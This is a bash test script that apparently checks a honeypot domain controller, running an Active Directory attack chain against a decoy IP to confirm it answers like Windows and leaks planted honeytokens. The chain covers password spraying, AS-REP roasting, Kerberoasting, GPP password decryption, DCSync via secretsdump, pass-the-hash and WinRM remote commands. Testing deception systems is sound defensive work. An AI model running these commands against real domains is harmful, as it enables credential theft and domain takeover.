#!/usr/bin/env bash
# SPDX-License-Identifier: PolyForm-Noncommercial-1.0.0
# Runs inside the attacker container (see ci/lab.sh). Each group runs at the same time and writes its own file.
set -uo pipefail
set -a; # shellcheck disable=SC1091
. /lab.env; set +a
: "${DECOY_IP:?}" "${DOMAIN:?}" "${DC:?}" "${NETBIOS:?}" "${ldap_u:?}" "${ldap_p:?}" "${asrep_u:?}" "${samr_u:?}" "${gpp_p:?}" "${samr_p:?}" "${script_p:?}" "${share_p:?}"
FQDN=$DC.$DOMAIN
echo "$DECOY_IP $FQDN $DOMAIN $DC" >> /etc/hosts
B=$(find /opt/pipx/venvs/impacket/bin -name GetNPUsers.py -printf '%h' -quit)
W=$(mktemp -d); cd "$W" || exit 1
has() { if grep -qE -- "$2" "$3"; then echo "ok    $1"; else echo "FAIL  $1"; tail -15 "$3" | cut -c1-200 | sed 's/^/        /'; fi; }
nxc --version > first 2>&1                                   # first run creates its database; not in parallel

names() {
  dig +short @"$DECOY_IP" SRV "_ldap._tcp.dc._msdcs.$DOMAIN" > srv; has "dig finds the domain controller" "389 ${FQDN,,}" srv
  dig +short @"$DECOY_IP" "$FQDN" > a; has "dig resolves its address" "^$DECOY_IP$" a
  dig @"$DECOY_IP" example.com > ext; has "other domains refused" "status: REFUSED" ext
  dig @"$DECOY_IP" axfr "$DOMAIN" > zone; has "zone transfer refused" "Transfer failed" zone
}
scan() {
  nmap -Pn -n -sV -p53,80,88,135,139,389,445,464,636,3268,3389,5985,9389,49664 "$DECOY_IP" > ports.out 2>&1
  has "nmap: DNS" "53/tcp .*Microsoft DNS" ports.out; has "nmap: web" "80/tcp .*Microsoft IIS httpd 10" ports.out
  has "nmap: Kerberos" "88/tcp .*Microsoft Windows Kerberos" ports.out; has "nmap: RDP" "3389/tcp .*ms-wbt-server" ports.out
  has "nmap: WinRM" "5985/tcp .*Microsoft HTTPAPI httpd 2.0" ports.out; has "nmap: password change port open" "464/tcp .*open" ports.out
  has "nmap: AD web services" "9389/tcp .*[.]NET Message Framing" ports.out
  has "nmap: RPC" "135/tcp .*Microsoft Windows RPC" ports.out; has "nmap: dynamic RPC port" "49664/tcp .*Microsoft Windows RPC" ports.out
  has "nmap: file sharing" "445/tcp .*open .*microsoft-ds" ports.out; has "nmap: NetBIOS" "139/tcp .*open" ports.out
  if grep -qi samba ports.out; then echo "FAIL  nmap recognises Samba"; grep -i samba ports.out; else echo "ok    nmap does not recognise Samba"; fi
  for p in 389 636 3268; do has "nmap: LDAP on $p" "^$p/tcp .*Microsoft Windows Active Directory LDAP" ports.out; done
}
scripts() {
  nmap -Pn -n -p3389 --script rdp-ntlm-info,rdp-enum-encryption "$DECOY_IP" > nse 2>&1
  has "nmap: Windows version over RDP" "Product_Version: 10.0.20348" nse; has "nmap: NLA required" "CredSSP \(NLA\): SUCCESS" nse
}
directory() {
  ldapsearch -x -LLL -o ldif-wrap=no -H "ldap://$DECOY_IP" -b "DC=${DOMAIN//./,DC=}" "(sAMAccountName=$ldap_u)" description > desc 2>&1
  if grep -qF -- "$ldap_p" desc; then echo "ok    ldapsearch: anonymous search shows the honeytoken"; else echo "FAIL  no honeytoken"; cat desc; fi
  LDAPTLS_REQCERT=never ldapwhoami -x -H "ldaps://$DECOY_IP" -D "$ldap_u@$DOMAIN" -w "$ldap_p" > whoami.out 2>&1
  has "ldapwhoami over TLS" "u:$NETBIOS.$ldap_u" whoami.out
  for u in $(ldapsearch -x -LLL -H "ldap://$DECOY_IP" -b "DC=${DOMAIN//./,DC=}" "(&(objectCategory=person)(!(adminCount=1)))" \
             sAMAccountName | awk '/^sAMAccountName/ {print $2}' | sed -n '20,27p'); do
    ldapwhoami -x -H "ldap://$DECOY_IP" -D "$u@$DOMAIN" -w "Tr0ub4dor&3" >> spray 2>&1
  done
  has "wrong passwords refused as Windows does" "data 52e" spray
}
collect() {
  timeout 100 nxc ldap "$FQDN" -u "$ldap_u" -p "$ldap_p" --bloodhound --dns-server "$DECOY_IP" -c All > bh 2>&1
  has "NetExec: honeytoken is an administrator" "Pwn3d!" bh; has "NetExec: BloodHound collection" "data collection completed" bh
}
tickets() {
  "$B/GetNPUsers.py" "$DOMAIN/$asrep_u" -dc-ip "$DECOY_IP" -no-pass > np 2>&1; has "impacket: AS-REP roasting" "krb5asrep.23.$asrep_u@" np
  "$B/GetUserSPNs.py" "$DOMAIN/$ldap_u:$ldap_p" -dc-ip "$DECOY_IP" -request > spn 2>&1; has "impacket: Kerberoasting" "krb5tgs.23.*${kerberoast_u:?}" spn
  "$B/getTGT.py" "$DOMAIN/$ldap_u:$ldap_p" -dc-ip "$DECOY_IP" > tgt 2>&1; has "impacket: ticket for the honeytoken" "Saving ticket" tgt
  timeout 60 nxc ldap "$FQDN" -u "$ldap_u" -p "$ldap_p" -k --kdcHost "$FQDN" --admin-count > k 2>&1
  has "NetExec: LDAP with Kerberos" "Pwn3d!" k
}
desktop() {
  Xvfb :9 >/dev/null 2>&1 & local x=$!
  sleep 1
  DISPLAY=:9 timeout 30 xfreerdp3 "/v:$DECOY_IP" "/u:$ldap_u" "/p:$ldap_p" "/d:$NETBIOS" /cert:ignore > rdp1 2>&1
  has "FreeRDP: honeytoken accepted, session denied" "ERRCONNECT_ACCESS_DENIED" rdp1
  DISPLAY=:9 timeout 30 xfreerdp3 "/v:$DECOY_IP" "/u:$ldap_u" /p:wrong "/d:$NETBIOS" /cert:ignore > rdp2 2>&1
  has "FreeRDP: wrong password refused" "ERRCONNECT_LOGON_FAILURE" rdp2
  kill $x
}
linux() {                                                    # MIT Kerberos: password change, LDAP signed with a ticket
  export KRB5_CONFIG=$W/krb5.conf KRB5CCNAME=$W/cc
  local r=${DOMAIN^^} u
  printf '[libdefaults]\n default_realm = %s\n rdns = false\n dns_lookup_kdc = false\n[realms]\n %s = {\n  kdc = %s\n  kpasswd_server = %s\n }\n' \
    "$r" "$r" "$DECOY_IP" "$DECOY_IP" > krb5.conf
  echo "$ldap_p" | kinit "$ldap_u" > k1 2>&1; klist >> k1 2>&1; has "kinit: ticket for the honeytoken" "krbtgt/$r@$r" k1
  for m in GSSAPI GSS-SPNEGO; do
    ldapsearch -Y "$m" -LLL -H "ldap://$FQDN" -b "DC=${DOMAIN//./,DC=}" "(sAMAccountName=krbtgt)" cn > "sasl.$m" 2>&1
    has "ldapsearch -Y $m: encrypted search" "^cn: krbtgt" "sasl.$m"
  done
  u=$(ldapsearch -x -LLL -H "ldap://$DECOY_IP" -b "DC=${DOMAIN//./,DC=}" "(&(objectCategory=person)(!(adminCount=1))(logonCount>=50)(!(userAccountControl:1.2.840.113556.1.4.803:=2)))" \
      sAMAccountName | awk '/^sAMAccountName/ {print $2}' | sed -n 40p)
  "$B/changepasswd.py" "$DOMAIN/$u@$FQDN" -newpass 'Obelix-2031' -protocol kpasswd -reset -altuser "$DOMAIN/$ldap_u" -altpass "$ldap_p" \
    -dc-ip "$DECOY_IP" > reset 2>&1; has "impacket: password reset with the honeytoken" "successfully" reset
  printf 'Obelix-2031\nAsterix-2032\nAsterix-2032\n' | KRB5CCNAME=$W/cc2 kpasswd "$u" > kpw 2>&1; has "kpasswd: password changed" "Password changed" kpw
  echo Asterix-2032 | KRB5CCNAME=$W/cc2 kinit "$u" > k2 2>&1; KRB5CCNAME=$W/cc2 klist > k3 2>&1; has "kinit with the new password" "krbtgt/$r@$r" k3
  printf 'Asterix-2032\nabc\nabc\n' | KRB5CCNAME=$W/cc2 kpasswd "$u" > weak 2>&1; has "kpasswd: weak password refused with the policy" "at least 7 characters" weak
  "$B/getST.py" -spn "cifs/$FQDN" -dc-ip "$DECOY_IP" "$DOMAIN/$ldap_u:$ldap_p" > st 2>&1; has "impacket: service ticket" "Saving ticket" st
  /opt/pipx/venvs/netexec/bin/python - "$FQDN" > psrp 2>&1 <<'PY'
import sys
from pypsrp.client import Client
print(Client(sys.argv[1], ssl=False, auth="kerberos", negotiate_service="HTTP").execute_cmd("whoami"))
PY
  has "pypsrp: remote command with a Kerberos ticket" "${NETBIOS,,}.*${ldap_u,,}" psrp
}
remote() {
  timeout 60 nxc winrm "$FQDN" -u "$ldap_u" -p "$ldap_p" -x "net user" > wr 2>&1
  has "NetExec: honeytoken gets a remote command prompt" "Pwn3d!" wr; has "NetExec: remote command answered" "Administrator" wr
  timeout 60 nxc winrm "$FQDN" -u "$ldap_u" -p wrong > wr2 2>&1; has "NetExec: wrong WinRM password refused" "\[-\]" wr2
}
soap() {                                                     # SoaPy over the AD web services, with the password and with a ticket
  local to=$DOMAIN/$ldap_u:$ldap_p@$FQDN
  timeout 60 SOAPy --data-file s0 -q '(objectClass=*)' -v "$to" > sp0 2>&1; has "SoaPy: whole directory read" "collection complete; printing [0-9]{3} objects" sp0
  if grep -qF -- "$ldap_p" sp0; then echo "ok    SoaPy: shows the honeytoken"; else echo "FAIL  no honeytoken over the web services"; fi
  timeout 60 SOAPy --data-file s1 --spn http/x --account "$asrep_u" "$to" > sp1 2>&1; has "SoaPy: change pretended" "written successfully" sp1
  timeout 60 SOAPy --data-file s2 --users "$DOMAIN/$ldap_u:wrong@$FQDN" > sp2 2>&1; has "SoaPy: wrong password refused" "SEC_E_LOGON_DENIED" sp2
  mkdir -p t; (cd t && "$B/getTGT.py" "$DOMAIN/$ldap_u:$ldap_p" -dc-ip "$DECOY_IP" && mv ./*.ccache cc) > sp3 2>&1
  KRB5CCNAME=$W/t/cc timeout 60 SOAPy --data-file s3 -k --admins -v "$DOMAIN/$ldap_u@$FQDN" > sp4 2>&1; has "SoaPy: Kerberos logon" "sAMAccountName: Administrator" sp4
}
files() {                                                    # SYSVOL and the other shares, as NetExec and impacket see them
  timeout 60 nxc smb "$DECOY_IP" -u "$ldap_u" -p "$ldap_p" --smb-timeout 15 --shares > sh1 2>&1
  has "NetExec: Windows Server 2022, signing required, no SMB1" "Windows Server 2022 Build 20348.*signing:True.*SMBv1:(False|None)" sh1
  has "NetExec: honeytoken is an administrator over SMB" "Pwn3d!" sh1
  for s in 'ADMIN[$] .*Remote Admin' 'C[$] .*Default share' 'IPC[$] .*Remote IPC' 'NETLOGON .*Logon server share' 'SYSVOL .*Logon server share'; do has "share: ${s%% *}" "$s" sh1; done
  if grep -qF -- "$share_p" sh1; then echo "ok    share list shows the honeytoken"; else echo "FAIL  no honeytoken in the share list"; fi
  timeout 60 nxc smb "$DECOY_IP" -u "$ldap_u" -p wrong > sh2 2>&1; has "NetExec: wrong SMB password refused" "STATUS_LOGON_FAILURE" sh2
  timeout 90 nxc smb "$DECOY_IP" -u "$ldap_u" -p "$ldap_p" --smb-timeout 15 -M gpp_password > gpp 2>&1
  # NetExec prints the decrypted cpassword as raw UTF-16 bytes (a null after each character); drop the nulls to compare
  if grep -qF -- "$gpp_p" < <(tr -d '\000' < gpp); then echo "ok    NetExec: policy password found and opened"; else echo "FAIL  NetExec: policy password found and opened"; grep -a Found gpp | cut -c1-160; fi
  printf 'use NETLOGON\ncat map_drives.bat\nput /etc/hostname\nuse Install\nls\nuse C$\nls\nexit\n' > cmds
  timeout 60 "$B/smbclient.py" "$DOMAIN/$ldap_u:$ldap_p@$DECOY_IP" -inputfile cmds > sh3 2>&1
  if grep -qF -- "$script_p" sh3; then echo "ok    logon script shows the honeytoken"; else echo "FAIL  no honeytoken in the logon script"; tail -20 sh3; fi
  has "nothing can be written" "STATUS_(ACCESS_DENIED|MEDIA_WRITE_PROTECTED)" sh3; has "the owner's own files are on the share" "readme-of-the-owner" sh3
  has "C\$ looks like a Windows disk" "Program Files" sh3
}
rpc() {
  timeout 60 nxc smb "$DECOY_IP" -u "$ldap_u" -p "$ldap_p" --smb-timeout 15 --users > us 2>&1; has "NetExec: about 200 users over RPC" "Enumerated [12][0-9]{2} local users" us
  if grep -qF -- "$samr_p" us; then echo "ok    account list shows the honeytoken"; else echo "FAIL  no honeytoken in the account list"; fi
  timeout 60 nxc smb "$DECOY_IP" -u "$ldap_u" -p "$ldap_p" --smb-timeout 15 --pass-pol > pol 2>&1; has "NetExec: default password policy" "Minimum password length: 7" pol
  timeout 60 "$B/lookupsid.py" "$DOMAIN/$ldap_u:$ldap_p@$DECOY_IP" 1010 > sid 2>&1; has "impacket: SID lookup" "512: $NETBIOS.Domain Admins" sid
  timeout 60 "$B/secretsdump.py" "$DOMAIN/$ldap_u:$ldap_p@$DECOY_IP" -just-dc-user "$samr_u" > dump 2>&1; has "impacket: DCSync gives a hash" "$samr_u:[0-9]+:[0-9a-f]{32}:[0-9a-f]{32}:::" dump
  local nt; nt=$(grep -oE ':[0-9a-f]{32}:::' dump | head -1 | tr -d :)
  timeout 60 nxc smb "$DECOY_IP" -u "$samr_u" -H "${nt:-0}" --smb-timeout 15 > pth 2>&1; has "NetExec: pass the hash" "\[\+\].*$samr_u" pth
  timeout 60 nxc ldap "$FQDN" -u "$samr_u" -H "${nt:-0}" > pth2 2>&1; has "NetExec: the same hash on LDAP" "\[\+\].*$samr_u" pth2
  mkdir -p r; (cd r && "$B/getTGT.py" "$DOMAIN/$ldap_u:$ldap_p" -dc-ip "$DECOY_IP" && mv ./*.ccache cc) > tg 2>&1
  echo shares > cmds2; KRB5CCNAME=$W/r/cc timeout 60 "$B/smbclient.py" -k -no-pass "$DOMAIN/$ldap_u@$FQDN" -dc-ip "$DECOY_IP" -inputfile cmds2 > kr 2>&1
  has "impacket: HoneyDC's Kerberos ticket opens the shares" "SYSVOL" kr
}
web() { curl -si "http://$DECOY_IP/" > iis; has "curl: IIS default page" "IIS Windows Server" iis; }

pids=()
for t in names scan scripts directory collect tickets desktop linux remote soap files rpc web; do $t > "out.$t" 2>&1 & pids+=($!); done
wait "${pids[@]}"
cat out.*
if grep -qh '^FAIL' out.*; then exit 1; fi
